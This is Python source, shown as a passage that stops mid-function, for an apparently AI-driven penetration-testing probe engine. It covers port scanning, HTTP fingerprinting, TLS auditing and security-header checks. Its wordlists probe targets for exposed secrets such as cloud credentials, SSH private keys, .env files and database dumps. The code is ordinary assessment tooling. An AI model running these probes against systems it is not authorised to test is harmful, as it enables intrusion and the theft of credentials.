"""
Kali AI - Python Probe Engine (real checks, no fabricated results)
==================================================================
When a Kali CLI binary (nmap, nikto, nuclei, gobuster, ...) is not installed,
the registry falls back to these probes instead of inventing output.

Every function here talks to the real target over the network and returns only
what was actually observed. When a check cannot run, the result says so, and an
empty finding list means "not observed" - never "pretend it was found".

Design notes:
  - Standard library only (socket / ssl / urllib); works on Windows and Kali.
  - Blocking calls run in worker threads so the asyncio agent loop is not stalled.
  - TLS verification is deliberately disabled: pentest targets routinely use
    self-signed or expired certificates and the audit needs to see them.
"""

from __future__ import annotations

import asyncio
import copy
import json
import random
import re
import socket
import ssl
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any, Iterable

USER_AGENT = "Mozilla/5.0 (compatible; KaliAI/3.1; security-assessment)"
MAX_BODY = 200_000

# ── Scan cache ────────────────────────────────────────────────────────────────
# nuclei, nikto, gobuster and dirb all sweep the same target. Without sharing,
# every one of them re-fetches the root page, the sensitive-file list and the
# wordlist paths, so the same URLs are requested three or four times and the
# same evidence is collected over and over. Probes memoise what they actually
# observed for a short window, so the tools in one assessment share a single
# sweep; the agent clears this between assessments (clear_scan_cache).
SCAN_CACHE_TTL = 300.0
SWEEP_BODY_LIMIT = 32_768
_scan_cache: dict[tuple[Any, ...], tuple[float, Any]] = {}


def clear_scan_cache() -> None:
    """Forget every memoised probe result (start of a fresh assessment)."""
    _scan_cache.clear()


def scan_cache_size() -> int:
    """Number of memoised observations (tests and diagnostics)."""
    return len(_scan_cache)


def _cache_get(key: tuple[Any, ...]) -> Any | None:
    hit = _scan_cache.get(key)
    if hit is None:
        return None
    stored_at, value = hit
    if time.monotonic() - stored_at > SCAN_CACHE_TTL:
        _scan_cache.pop(key, None)
        return None
    return copy.deepcopy(value)


def _cache_put(key: tuple[Any, ...], value: Any) -> None:
    if len(_scan_cache) > 2048:
        _scan_cache.clear()
    _scan_cache[key] = (time.monotonic(), copy.deepcopy(value))


async def _sweep_get(
    url: str, timeout: float, cookies: dict[str, str] | None = None
) -> dict[str, Any]:
    """GET one path per scan window; overlapping sweeps share the response."""
    key = ("get", url, tuple(sorted((cookies or {}).items())))
    cached = _cache_get(key)
    if cached is not None:
        return cached
    res = await http_request(
        url, timeout=timeout, body_limit=SWEEP_BODY_LIMIT, cookies=cookies
    )
    _cache_put(key, res)
    return res

# ── Port sets ────────────────────────────────────────────────────────────────

SERVICE_BY_PORT: dict[int, str] = {
    20: "ftp-data", 21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns",
    67: "dhcp", 69: "tftp", 79: "finger", 80: "http", 88: "kerberos",
    110: "pop3", 111: "rpcbind", 119: "nntp", 123: "ntp", 135: "msrpc",
    137: "netbios-ns", 138: "netbios-dgm", 139: "netbios-ssn", 143: "imap",
    161: "snmp", 162: "snmptrap", 179: "bgp", 389: "ldap", 443: "https",
    445: "microsoft-ds", 465: "smtps", 500: "isakmp", 512: "exec",
    513: "login", 514: "shell", 515: "printer", 548: "afp", 554: "rtsp",
    587: "submission", 623: "ipmi", 631: "ipp", 636: "ldaps", 873: "rsync",
    990: "ftps", 993: "imaps", 995: "pop3s", 1025: "nfs-or-iis",
    1080: "socks", 1099: "rmiregistry", 1194: "openvpn", 1433: "ms-sql-s",
    1521: "oracle", 1723: "pptp", 1883: "mqtt", 2049: "nfs", 2082: "cpanel",
    2083: "cpanel-ssl", 2086: "whm", 2087: "whm-ssl", 2181: "zookeeper",
    2222: "ssh-alt", 2375: "docker", 2376: "docker-ssl", 2379: "etcd",
    3000: "http-dev", 3128: "squid", 3260: "iscsi", 3268: "globalcatLDAP",
    3306: "mysql", 3389: "ms-wbt-server", 4369: "epmd", 4443: "https-alt",
    5000: "http-dev", 5432: "postgresql", 5601: "kibana", 5672: "amqp",
    5900: "vnc", 5984: "couchdb", 5985: "winrm-http", 5986: "winrm-https",
    6000: "x11", 6379: "redis", 6443: "k8s-api", 7001: "weblogic",
    8000: "http-alt", 8008: "http-alt", 8009: "ajp13", 8080: "http-proxy",
    8081: "http-alt", 8088: "radan-http", 8090: "http-alt", 8161: "activemq",
    8443: "https-alt", 8500: "consul", 8888: "http-alt", 8983: "solr",
    9000: "cslistener", 9042: "cassandra", 9090: "zeus-admin",
    9092: "kafka", 9200: "elasticsearch", 9300: "elasticsearch-cluster",
    9418: "git", 9999: "abyss", 10000: "webmin", 11211: "memcached",
    15672: "rabbitmq-mgmt", 27017: "mongodb", 27018: "mongodb",
    28017: "mongodb-web", 50000: "sap", 50070: "hdfs",
}

_TOP_100 = [
    7, 9, 13, 21, 22, 23, 25, 26, 37, 53, 79, 80, 81, 88, 106, 110, 111, 113,
    119, 135, 139, 143, 144, 179, 199, 389, 427, 443, 444, 445, 465, 513, 514,
    515, 543, 544, 548, 554, 587, 631, 646, 873, 990, 993, 995, 1025, 1026,
    1027, 1028, 1029, 1110, 1433, 1720, 1723, 1755, 1900, 2000, 2001, 2049,
    2121, 2717, 3000, 3128, 3306, 3389, 3986, 4899, 5000, 5009, 5051, 5060,
    5101, 5190, 5357, 5432, 5631, 5666, 5800, 5900, 6000, 6001, 6646, 7070,
    8000, 8008, 8009, 8080, 8081, 8443, 8888, 9100, 9999, 10000, 32768,
    49152, 49153, 49154, 49155, 49156, 49157,
]

QUICK_PORTS: list[int] = sorted(set(_TOP_100))

# Standard profile = every well-known port (1-1024) plus the curated list.
STANDARD_PORTS: list[int] = sorted(set(_TOP_100) | set(range(1, 1025)))

# ── Wordlists (built in, so no SecLists download is required) ────────────────

SENSITIVE_PATHS: list[str] = [
    "/.git/HEAD", "/.git/config", "/.svn/entries", "/.hg/requires",
    "/.env", "/.env.local", "/.env.backup", "/.env.production",
    "/config.php.bak", "/config.php~", "/configuration.php.bak",
    "/wp-config.php.bak", "/wp-config.php~", "/web.config", "/.htaccess",
    "/backup.zip", "/backup.tar.gz", "/backup.sql", "/db.sql", "/dump.sql",
    "/database.sql", "/site.zip", "/www.zip", "/backup/", "/old/",
    "/phpinfo.php", "/info.php", "/test.php", "/i.php",
    "/server-status", "/server-info", "/.DS_Store", "/crossdomain.xml",
    "/composer.json", "/composer.lock", "/package.json", "/yarn.lock",
    "/Dockerfile", "/docker-compose.yml", "/.dockerenv",
    "/robots.txt", "/sitemap.xml", "/security.txt", "/.well-known/security.txt",
    "/actuator", "/actuator/env", "/actuator/health", "/actuator/heapdump",
    "/swagger.json", "/swagger-ui.html", "/api/swagger.json", "/openapi.json",
    "/jmx-console/", "/console/", "/manager/html", "/host-manager/html",
    "/id_rsa", "/.ssh/id_rsa", "/.aws/credentials", "/credentials.json",
    "/adminer.php", "/phpmyadmin/", "/pma/", "/admin/", "/administrator/",
    "/api/", "/graphql", "/.gitignore", "/README.md", "/CHANGELOG.md",
]

CONTENT_WORDS: list[str] = [
    "admin", "administrator", "login", "logout", "dashboard", "panel",
    "wp-admin", "wp-login.php", "wp-content", "wp-includes", "wp-json",
    "api", "api/v1", "api/v2", "graphql", "docs", "swagger", "openapi",
    "backup", "backups", "bak", "old", "new", "test", "dev", "staging",
    "tmp", "temp", "cache", "config", "conf", "settings", "setup",
    "install", "uploads", "upload", "files", "file", "download", "downloads",
    "images", "img", "assets", "static", "media", "css", "js",
    "includes", "inc", "src", "lib", "vendor", "node_modules",
    "db", "database", "sql", "data", "logs", "log", "error_log",
    "phpinfo.php", "info.php", "test.php", "server-status", "status",
    "health", "healthz", "metrics", "debug", "trace", "console",
    "user", "users", "account", "accounts", "profile", "register",
    "signup", "signin", "auth", "oauth", "sso", "token", "tokens",
    "secret", "secrets", "private", "internal", "intranet", "portal",
    "cgi-bin", "shell", "cmd", "exec", "run", "system",
    "robots.txt", "sitemap.xml", "crossdomain.xml", "security.txt",
    "web.config", ".htaccess", ".git", ".env", ".svn",
    "admin.php", "admin.html", "manage", "management", "cpanel",
    "ftp", "ssh", "vpn", "mail", "webmail", "phpmyadmin", "pma",
]

SUBDOMAIN_WORDS: list[str] = [
    "www", "mail", "smtp", "imap", "pop", "pop3", "webmail", "mx",
    "ns1", "ns2", "ns3", "dns", "dns1", "dns2", "vpn", "remote",
    "ftp", "sftp", "ssh", "dev", "develop", "development", "staging",
    "stage", "test", "testing", "qa", "uat", "demo", "sandbox", "beta",
    "api", "api2", "app", "apps", "admin", "portal", "intranet",
    "git", "gitlab", "github", "jenkins", "ci", "cd", "build",
    "cdn", "static", "assets", "img", "images", "media", "files",
    "blog", "shop", "store", "pay", "payments", "billing",
    "db", "mysql", "sql", "postgres", "redis", "mongo", "elastic",
    "backup", "old", "new", "legacy", "archive", "mobile", "m",
    "docs", "doc", "wiki", "support", "help", "status", "monitor",
    "monitoring", "grafana", "kibana", "prometheus", "jira", "confluence",
    "auth", "sso", "login", "id", "accounts", "sso2", "vpn2",
]


# ── Helpers ─────────────────────────────────────────────────────────────────

def host_of(target: str) -> str:
    """Return the bare hostname/IP from a URL, host:port, or host string."""
    t = (target or "").strip()
    if not t:
        return "localhost"
    if "://" in t:
        try:
            return urllib.parse.urlparse(t).hostname or t
        except Exception:
            return t
    t = t.split("/")[0]
    if t.startswith("["):  # IPv6 literal
        return t.strip("[]").split("]")[0]
    if t.count(":") == 1:
        host, _, port = t.partition(":")
        if port.isdigit():
            return host
    return t


def base_url(target: str, default_scheme: str = "http") -> str:
    """Return a normalised scheme://host[:port] base URL."""
    t = (target or "").strip()
    if not t:
        return "http://localhost"
    if t.startswith(("http://", "https://")):
        parsed = urllib.parse.urlparse(t)
        return f"{parsed.scheme}://{parsed.netloc}"
    return f"{default_scheme}://{t.split('/')[0]}"


def _ssl_context() -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Return 3xx responses to the caller instead of following them."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D102
        return None


_OPENER = urllib.request.build_opener(_NoRedirect())

# ── Runtime HTTP policy (custom headers, proxy, polite rate limiting) ────────
import threading as _threading

_HTTP_POLICY_LOCK = _threading.Lock()
_DEFAULT_HEADERS: dict[str, str] = {}
_PROXY_URL: str = ""
_RATE_LIMIT_RPS: float = 0.0
_LAST_REQ_AT: float = 0.0


def configure_http_client(
    *,
    headers: dict[str, str] | None = None,
    proxy: str = "",
    rate_limit: float = 0.0,
) -> None:
    """Configure optional default headers, proxy URL, and max requests/sec."""
    global _OPENER, _DEFAULT_HEADERS, _PROXY_URL, _RATE_LIMIT_RPS
    with _HTTP_POLICY_LOCK:
        _DEFAULT_HEADERS = dict(headers or {})
        _PROXY_URL = (proxy or "").strip()
        _RATE_LIMIT_RPS = max(0.0, float(rate_limit or 0.0))
        handlers: list[Any] = [_NoRedirect()]
        if _PROXY_URL:
            handlers.append(
                urllib.request.ProxyHandler({"http": _PROXY_URL, "https": _PROXY_URL})
            )
        _OPENER = urllib.request.build_opener(*handlers)


def reset_http_client() -> None:
    """Restore default direct opener, no extra headers, and no rate limit."""
    configure_http_client(headers=None, proxy="", rate_limit=0.0)


def _respect_rate_limit() -> None:
    global _LAST_REQ_AT
    with _HTTP_POLICY_LOCK:
        rps = _RATE_LIMIT_RPS
        if rps <= 0:
            return
        min_gap = 1.0 / rps
        now = time.monotonic()
        wait = (_LAST_REQ_AT + min_gap) - now
        if wait > 0:
            time.sleep(min(wait, 5.0))
        _LAST_REQ_AT = time.monotonic()


def _headers_to_dict(headers: Any) -> dict[str, str]:
    out: dict[str, str] = {}
    if headers is None:
        return out
    try:
        items = headers.items()
    except Exception:
        return out
    for k, v in items:
        out[k] = v
    return out


def _http_once(
    url: str,
    method: str,
    headers: dict[str, str],
    timeout: float,
    body_limit: int,
    data: bytes | None = None,
) -> dict[str, Any]:
    _respect_rate_limit()
    req = urllib.request.Request(url, headers=headers, method=method, data=data)
    started = time.monotonic()
    try:
        with _OPENER.open(req, timeout=timeout) as resp:
            raw = resp.read(body_limit)
            return {
                "url": url,
                "status": int(getattr(resp, "status", 0) or 0),
                "headers": _headers_to_dict(resp.headers),
                "body": raw.decode("utf-8", errors="replace"),
                "body_len": len(raw),
                "elapsed": round(time.monotonic() - started, 3),
                "error": "",
            }
    except urllib.error.HTTPError as exc:
        raw = b""
        try:
            raw = exc.read(body_limit)
        except Exception:
            pass
        return {
            "url": url,
            "status": int(exc.code or 0),
            "headers": _headers_to_dict(exc.headers),
            "body": raw.decode("utf-8", errors="replace"),
            "body_len": len(raw),
            "elapsed": round(time.monotonic() - started, 3),
            "error": "",
        }
    except Exception as exc:
        return {
            "url": url,
            "status": 0,
            "headers": {},
            "body": "",
            "body_len": 0,
            "elapsed": round(time.monotonic() - started, 3),
            "error": f"{type(exc).__name__}: {exc}",
        }


def _http_blocking(
    url: str,
    method: str,
    extra_headers: dict[str, str] | None,
    timeout: float,
    max_redirects: int,
    body_limit: int,
    data: bytes | None = None,
) -> dict[str, Any]:
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Connection": "close",
    }
    with _HTTP_POLICY_LOCK:
        if _DEFAULT_HEADERS:
            headers.update(_DEFAULT_HEADERS)
    if extra_headers:
        headers.update(extra_headers)

    current = url
    chain: list[dict[str, Any]] = []
    # A login usually answers 302 and puts the session on that hop, so the
    # cookies have to survive the redirect that follows it.
    set_cookies: list[str] = []
    for _hop in range(max_redirects + 1):
        result = _http_once(current, method, headers, timeout, body_limit, data)
        set_cookies.extend(
            value for key, value in result["headers"].items() if key.lower() == "set-cookie"
        )
        status = result["status"]
        location = ""
        for key, value in result["headers"].items():
            if key.lower() == "location":
                location = value
                break
        if status in (301, 302, 303, 307, 308) and location and len(chain) < max_redirects:
            nxt = urllib.parse.urljoin(current, location)
            chain.append({"from": current, "status": status, "to": nxt})
            current = nxt
            method = "GET"
            data = None
            continue
        result["redirects"] = chain
        result["final_url"] = current
        result["set_cookie"] = set_cookies
        return result

    return {
        "url": url, "final_url": current, "status": 0, "headers": {},
        "body": "", "body_len": 0, "elapsed": 0.0,
        "redirects": chain, "error": "Too many redirects",
    }


async def http_request(
    url: str,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    timeout: float = 8.0,
    max_redirects: int = 5,
    body_limit: int = MAX_BODY,
    data: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    json_body: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Perform one HTTP request (blocking work in a worker thread).

    ``data`` submits the request as an application/x-www-form-urlencoded POST,
    which is how login and search forms are tested during an attack run.
    ``json_body`` submits a JSON body (API endpoints behind single-page apps).
    ``cookies`` carries a session, so an authenticated attack stays logged in.
    """
    body: bytes | None = None
    extra: dict[str, str] = {}
    if cookies:
        extra["Cookie"] = "; ".join(
            f"{k}={v}" for k, v in cookies.items() if k and v is not None
        )
    if json_body is not None:
        body = json.dumps(json_body).encode("utf-8")
        extra["Content-Type"] = "application/json"
        if method.upper() == "GET":
            method = "POST"
    elif data is not None:
        body = urllib.parse.urlencode(data).encode()
        extra["Content-Type"] = "application/x-www-form-urlencoded"
        method = "POST"
    if headers:
        extra.update(headers)
    return await asyncio.to_thread(
        _http_blocking, url, method, extra, timeout, max_redirects, body_limit, body
    )


# ── HTTP fingerprint + header analysis ──────────────────────────────────────

_TITLE_RE = re.compile(r"<title[^>]*>(.*?)</title>", re.IGNORECASE | re.DOTALL)
_GENERATOR_RE = re.compile(
    r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']([^"\']+)', re.IGNORECASE
)
_VERSION_RE = re.compile(r"([A-Za-z][\w.+\-]*)/(\d+(?:\.\d+)+)")


def extract_title(body: str) -> str:
    m = _TITLE_RE.search(body or "")
    if not m:
        return ""
    return re.sub(r"\s+", " ", m.group(1)).strip()[:200]


def extract_generator(body: str) -> str:
    m = _GENERATOR_RE.search(body or "")
    return m.group(1).strip() if m else ""


def _response_cookies(response: dict[str, Any]) -> list[dict[str, Any]]:
    """Every cookie the response set, including cookies set on redirect hops."""
    raw = list(response.get("set_cookie") or [])
    raw.extend(
        value for key, value in (response.get("headers") or {}).items()
        if key.lower() == "set-cookie"
    )
    cookies: list[dict[str, Any]] = []
    for value in raw:
        cookies.extend(_parse_cookies({"set-cookie": value}))
    return cookies


def _parse_cookies(headers: dict[str, str]) -> list[dict[str, Any]]:
    cookies: list[dict[str, Any]] = []
    for key, value in headers.items():
        if key.lower() != "set-cookie":
            continue
        for cookie in re.split(r",(?=[^;]+=)", value):
            parts = [p.strip() for p in cookie.split(";") if p.strip()]
            if not parts or "=" not in parts[0]:
                continue
            name, _, val = parts[0].partition("=")
            flags = {p.lower() for p in parts[1:]}
            cookies.append({
                "name": name.strip(),
                "value": val.strip(),
                "secure": "secure" in flags,
                "httponly": "httponly" in flags,
                "samesite": next((p.split("=", 1)[1] for p in parts[1:]
                                  if p.lower().startswith("samesite=")), ""),
            })
    return cookies


async def probe_http(url: str, timeout: float = 8.0) -> dict[str, Any]:
    """Fetch a URL once per scan window and return what the response shows."""
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    key = ("probe_http", url, timeout)
    cached = _cache_get(key)
    if cached is not None:
        return cached
    result = await _probe_http_uncached(url, timeout)
    if result["status"]:
        # A dead or erroring target is not memoised: a retry must be able to work.
        _cache_put(key, result)
    return result


async def _probe_http_uncached(url: str, timeout: float = 8.0) -> dict[str, Any]:
    if not url.startswith(("http://", "https://")):
        url = f"http://{url}"
    res = await http_request(url, timeout=timeout)
    headers = res["headers"]
    body = res["body"]
    server = next((v for k, v in headers.items() if k.lower() == "server"), "")
    powered = next((v for k, v in headers.items() if k.lower() == "x-powered-by"), "")
    return {
        "url": res.get("final_url", url),
        "status": res["status"],
        "headers": headers,
        "server": server,
        "x_powered_by": powered,
        "title": extract_title(body),
        "generator": extract_generator(body),
        "cookies": _parse_cookies(headers),
        "redirects": res.get("redirects", []),
        "body_len": res["body_len"],
        "body": body,
        "elapsed": res["elapsed"],
        "error": res["error"],
    }


_TECH_SIGNATURES: list[tuple[str, str, str]] = [
    ("WordPress", r"/wp-content/|/wp-includes/|wp-json", "CMS"),
    ("Drupal", r"Drupal\.settings|/sites/default/files/|drupal.js", "CMS"),
    ("Joomla", r"/media/system/js/|content=[\"']Joomla", "CMS"),
    ("Magento", r"/static/version\d+/|Mage\.Cookies|mage/cookies", "E-commerce"),
    ("Shopify", r"cdn\.shopify\.com|Shopify\.theme", "E-commerce"),
    ("PrestaShop", r"prestashop|var\s+prestashop", "E-commerce"),
    ("Laravel", r"laravel_session|XSRF-TOKEN", "Web Framework"),
    ("Django", r"csrfmiddlewaretoken|__admin_media_prefix__", "Web Framework"),
    ("Ruby on Rails", r"csrf-token.*?rails|_rails_session|action_dispatch", "Web Framework"),
    ("ASP.NET", r"__VIEWSTATE|ASP\.NET|\.aspx", "Web Framework"),
    ("Express", r"X-Powered-By:\s*Express|connect\.sid", "Web Framework"),
    ("Spring", r"JSESSIONID|Whitelabel Error Page", "Web Framework"),
    ("Flask", r"Werkzeug|session=.+\.[A-Za-z0-9_\-]{20,}", "Web Framework"),
    ("jQuery", r"jquery[-.]?(\d+\.\d+\.\d+)?(?:\.min)?\.js", "JavaScript Library"),
    ("React", r"__REACT_DEVTOOLS|data-reactroot|react-dom", "JavaScript Library"),
    ("Vue.js", r"__VUE__|vue(?:\.min)?\.js", "JavaScript Library"),
    ("Angular", r"ng-version=|angular(?:\.min)?\.js", "JavaScript Library"),
    ("Bootstrap", r"bootstrap(?:\.min)?\.(?:css|js)", "CSS Framework"),
    ("Tailwind CSS", r"tailwind", "CSS Framework"),
    ("Cloudflare", r"cloudflare|__cf_bm|cf-ray", "CDN / WAF"),
    ("Akamai", r"akamai|ak-bmsc", "CDN / WAF"),
    ("Nginx", r"nginx", "Web Server"),
    ("Apache", r"apache", "Web Server"),
    ("Microsoft IIS", r"microsoft-iis", "Web Server"),
    ("OpenSSL", r"openssl", "Cryptography"),
    ("PHP", r"PHPSESSID|X-Powered-By:\s*PHP|\.php", "Programming Language"),
    ("Google Analytics", r"googletagmanager|google-analytics", "Analytics"),
]


def detect_technologies(probe: dict[str, Any]) -> list[dict[str, str]]:
    """Detect technologies from real response headers and body markers."""
    body = probe.get("body") or ""
    headers = probe.get("headers") or {}
    header_blob = "\n".join(f"{k}: {v}" for k, v in headers.items())
    haystack = f"{header_blob}\n{body}"

    found: dict[str, dict[str, str]] = {}

    for name, pattern, category in _TECH_SIGNATURES:
        if re.search(pattern, haystack, re.IGNORECASE):
            found[name.lower()] = {"name": name, "version": "", "category": category}

    # Versions from Server / X-Powered-By headers
    for raw in (probe.get("server", ""), probe.get("x_powered_by", "")):
        for token in re.split(r"[\s,]+", raw or ""):
            m = _VERSION_RE.fullmatch(token.strip())
            if not m:
                continue
            product, version = m.group(1), m.group(2)
            key = product.lower()
            if key in found:
                found[key]["version"] = version
            elif key in {"nginx", "apache", "openssl", "iis", "php", "express"}:
                found[key] = {
                    "name": product,
                    "version": version,
                    "category": "Web Server" if key in {"nginx", "apache", "iis"} else "Detected",
                }

    # Version from generator meta tag
    gen = probe.get("generator", "")
    if gen:
        gname = gen.split()[0] if gen.split() else gen
        gver = ""
        gm = re.search(r"(\d+(?:\.\d+)+)", gen)
        if gm:
            gver = gm.group(1)
        for key, entry in found.items():
            if key in gen.lower():
                entry["version"] = entry["version"] or gver
                break
        else:
            found[gname.lower()] = {
                "name": gname, "version": gver, "category": "CMS / Generator",
            }

    return sorted(found.values(), key=lambda t: t["name"])


_SECURITY_HEADERS: list[tuple[str, str, str]] = [
    ("Strict-Transport-Security", "Missing HSTS header",
     "Allows SSL-stripping and downgrade attacks on repeat visitors."),
    ("Content-Security-Policy", "Missing Content-Security-Policy header",
     "Removes the browser's main defence against script injection / XSS."),
    ("X-Frame-Options", "Missing X-Frame-Options header",
     "Page can be framed, enabling clickjacking attacks."),
    ("X-Content-Type-Options", "Missing X-Content-Type-Options header",
     "Browsers may MIME-sniff responses, enabling content-type confusion attacks."),
    ("Referrer-Policy", "Missing Referrer-Policy header",
     "Sensitive URLs may leak to third parties through the Referer header."),
    ("Permissions-Policy", "Missing Permissions-Policy header",
     "Browser features (camera, geolocation, ...) are not restricted."),
]


def security_header_findings(probe: dict[str, Any]) -> list[dict[str, Any]]:
    """Return findings derived from the real response headers of one request."""
    findings: list[dict[str, Any]] = []
    if probe.get("status", 0) == 0:
        return findings

    headers = probe.get("headers") or {}
    lowered = {k.lower(): v for k, v in headers.items()}
    is_https = str(probe.get("url", "")).startswith("https://")

    for header, title, why in _SECURITY_HEADERS:
        if header == "Strict-Transport-Security" and not is_https:
            continue
        if header.lower() in lowered:
            continue
        findings.append({
            "name": title,
            "severity": "low" if header != "Content-Security-Policy" else "medium",
            "description": f"The response does not set the {header} header. {why}",
            "evidence": f"Header '{header}' absent from HTTP {probe.get('status')} response",
            "remediation": f"Add the {header} response header at the web server or application layer.",
        })

    server = lowered.get("server", "")
    if server:
        findings.append({
            "name": f"Server banner discloses software: {server}",
            "severity": "low",
            "description": f"The Server header reveals {server}, which lets an attacker map the exact "
                           "software build to known exploits.",
            "evidence": f"Server: {server}",
            "remediation": "Suppress or genericise the Server header (nginx: server_tokens off).",
        })

    powered = lowered.get("x-powered-by", "")
    if powered:
        findings.append({
            "name": f"X-Powered-By discloses runtime: {powered}",
            "severity": "low",
            "description": f"The application advertises its runtime via X-Powered-By: {powered}.",
            "evidence": f"X-Powered-By: {powered}",
            "remediation": "Remove the X-Powered-By header (expose_php = Off, or strip at the proxy).",
        })

    acao = lowered.get("access-control-allow-origin", "")
    acac = lowered.get("access-control-allow-credentials", "")
    if acao == "*" and acac.lower() == "true":
        findings.append({
            "name": "CORS misconfiguration: wildcard origin with credentials",
            "severity": "high",
            "description": "Access-Control-Allow-Origin is '*' while credentials are allowed, "
                           "which lets any site read authenticated responses.",
            "evidence": "Access-Control-Allow-Origin: * | Access-Control-Allow-Credentials: true",
            "remediation": "Echo only an explicit allowlist of trusted origins and drop the wildcard.",
        })
    elif acao == "*":
        findings.append({
            "name": "CORS wildcard origin",
            "severity": "low",
            "description": "Any origin may read responses cross-origin via Access-Control-Allow-Origin: *.",
            "evidence": "Access-Control-Allow-Origin: *",
            "remediation": "Restrict CORS to the origins that actually need it.",
        })

    for cookie in probe.get("cookies", []):
        if not cookie.get("secure"):
            findings.append({
                "name": f"Cookie without Secure flag: {cookie['name']}",
                "severity": "low",
                "description": f"Cookie '{cookie['name']}' can be transmitted over plain HTTP.",
                "evidence": f"Set-Cookie: {cookie['name']}=... (no Secure attribute)",
                "remediation": "Set the Secure attribute on all session cookies.",
            })
        if not cookie.get("httponly"):
            findings.append({
                "name": f"Cookie without HttpOnly flag: {cookie['name']}",
                "severity": "low",
                "description": f"Cookie '{cookie['name']}' is readable from JavaScript, so any XSS "
                               "escalates to session theft.",
                "evidence": f"Set-Cookie: {cookie['name']}=... (no HttpOnly attribute)",
                "remediation": "Set HttpOnly on session and authentication cookies.",
            })

    for hop in probe.get("redirects", []):
        if str(hop.get("to", "")).startswith("http://") and is_https:
            findings.append({
                "name": "HTTPS redirects downgrade to plain HTTP",
                "severity": "medium",
                "description": "An HTTPS endpoint redirects to an http:// URL, exposing the session to interception.",
                "evidence": f"{hop.get('from')} -> {hop.get('to')}",
                "remediation": "Redirect only between HTTPS URLs.",
            })
            break

    return findings


# ── TLS audit ───────────────────────────────────────────────────────────────

_TLS_VERSIONS: list[tuple[str, ssl.TLSVersion | None]] = [
    ("SSLv3", getattr(ssl.TLSVersion, "SSLv3", None)),
    ("TLS 1.0", getattr(ssl.TLSVersion, "TLSv1", None)),
    ("TLS 1.1", getattr(ssl.TLSVersion, "TLSv1_1", None)),
    ("TLS 1.2", getattr(ssl.TLSVersion, "TLSv1_2", None)),
    ("TLS 1.3", getattr(ssl.TLSVersion, "TLSv1_3", None)),
]

_WEAK_CIPHER_RE = re.compile(r"RC4|3DES|DES|NULL|EXPORT|MD5|anon", re.IGNORECASE)


def _handshake(
    host: str,
    port: int,
    version: ssl.TLSVersion | None,
    timeout: float,
) -> tuple[bool, str, str]:
    """Attempt one TLS handshake at a forced protocol version."""
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        if version is not None:
            ctx.minimum_version = version
            ctx.maximum_version = version
        with socket.create_connection((host, port), timeout=timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as tls:
                cipher = tls.cipher()
                return True, (cipher[0] if cipher else ""), (tls.version() or "")
    except Exception:
        return False, "", ""


def _certificate_info(host: str, port: int, timeout: float) -> dict[str, Any]:
    info: dict[str, Any] = {}
    try:
        ctx = _ssl_context()
        with socket.create_connection((host, port), timeout=timeout) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as tls:
                der = tls.getpeercert(binary_form=True)
                cipher = tls.cipher()
                if cipher:
                    info["cipher"] = cipher[0]
                    info["cipher_bits"] = cipher[2] if len(cipher) > 2 else 0
                info["protocol"] = tls.version()
        if not der:
            return info
        pem = ssl.DER_cert_to_PEM_cert(der)
        with tempfile.NamedTemporaryFile("w", suffix=".pem", delete=False) as fh:
            fh.write(pem)
            path = fh.name
        try:
            decoded = ssl._ssl._test_decode_cert(path)  # type: ignore[attr-defined]
        finally:
            try:
                import os
                os.unlink(path)
            except Exception:
                pass
        subject = {k: v for rdn in decoded.get("subject", ()) for k, v in rdn}
        issuer = {k: v for rdn in decoded.get("issuer", ()) for k, v in rdn}
        info.update({
            "subject": subject.get("commonName", ""),
            "issuer": issuer.get("organizationName") or issuer.get("commonName", ""),
            "not_before": decoded.get("notBefore", ""),
            "not_after": decoded.get("notAfter", ""),
            "san": [v for k, v in decoded.get("subjectAltName", ()) if k == "DNS"][:50],
            "self_signed": subject == issuer,
        })
        from datetime import datetime, timezone
        not_after = decoded.get("notAfter", "")
        if not_after:
            expiry = datetime.strptime(not_after, "%b %d %H:%M:%S %Y %Z").replace(tzinfo=timezone.utc)
            info["days_remaining"] = (expiry - datetime.now(timezone.utc)).days
            info["expired"] = info["days_remaining"] < 0
    except Exception as exc:
        info["error"] = f"{type(exc).__name__}: {exc}"
    return info


async def tls_audit(host: str, port: int = 443, timeout: float = 8.0) -> dict[str, Any]:
    """Probe which TLS versions a host really accepts and inspect its certificate."""
    name = host_of(host)
    protocols: dict[str, str] = {}
    ciphers: dict[str, str] = {}

    checks = await asyncio.gather(*[
        asyncio.to_thread(_handshake, name, port, ver, timeout)
        for _label, ver in _TLS_VERSIONS
    ])
    for (label, _ver), (ok, cipher, negotiated) in zip(_TLS_VERSIONS, checks):
        protocols[label] = "enabled" if ok else "disabled"
        if ok and cipher:
            ciphers[label] = cipher

    cert = await asyncio.to_thread(_certificate_info, name, port, timeout)

    weak = sorted({p for p, c in ciphers.items() if _WEAK_CIPHER_RE.search(c)})
    return {
        "host": name,
        "port": port,
        "protocols": protocols,
        "ciphers": ciphers,
        "weak_protocols": weak,
        "certificate": cert,
        "reachable": any(v == "enabled" for v in protocols.values()),
    }


# ── Port scan ───────────────────────────────────────────────────────────────

_BANNER_PROBES = {
    80: b"HEAD / HTTP/1.0\r\nHost: {host}\r\n\r\n",
    8080: b"HEAD / HTTP/1.0\r\nHost: {host}\r\n\r\n",
    8000: b"HEAD / HTTP/1.0\r\nHost: {host}\r\n\r\n",
    443: None,
    22: None,
    21: None,
    25: None,
    110: None,
    143: None,
    3306: None,
    6379: b"INFO\r\n",
    11211: b"version\r\n",
}


def _version_from_banner(banner: str) -> str:
    m = re.search(r"([A-Za-z][\w.\-]+)[/ ]v?(\d+(?:\.\d+)+)", banner)
    if m:
